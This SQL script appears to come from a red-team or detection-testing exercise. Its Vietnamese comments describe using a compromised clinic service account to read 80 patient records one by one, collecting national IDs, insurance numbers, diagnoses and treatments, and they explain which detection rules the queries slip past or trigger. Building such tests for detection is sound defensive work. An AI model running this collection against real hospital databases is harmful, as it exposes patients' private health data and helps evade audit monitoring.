-- variant_scripted_rowbyrow_exfil_P4C.sql - Kich ban 3, pha P4C: doc lap tung ho so (MITRE T1005).
-- Chay duoi CLINIC\SVC_HIS_Report bi chiem (guide 7.3), khi audit con bat va truoc P4.
-- Moi cau giong tra cuu hop le nen SC3-V4 mien tru; 80 cau lien tiep vuot nguong nen SC3-V3 bat.
-- Dung EXEC voi cau ghep san de moi vong la mot cau lenh rieng, statement ghi ro ma ho so.
-- Vai tro va gioi han (doc cham duoi nguong): docs/METHODOLOGY.md muc 9.
SET NOCOUNT ON;
SELECT SYSUTCDATETIME() AS P4C_BatDau;
GO
DECLARE @i INT = 1, @sql NVARCHAR(600);
WHILE @i <= 80
BEGIN
    DECLARE @id VARCHAR(20) = 'BA2026_' + RIGHT('0000' + CAST(@i AS VARCHAR(4)), 4);
    SET @sql = N'SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri, DaKySoTT13 '
             + N'FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE MaBenhAn = ''' + @id + N''';';
    EXEC (@sql);
    SET @i = @i + 1;
END
GO
SELECT SYSUTCDATETIME() AS P4C_KetThuc;
GO
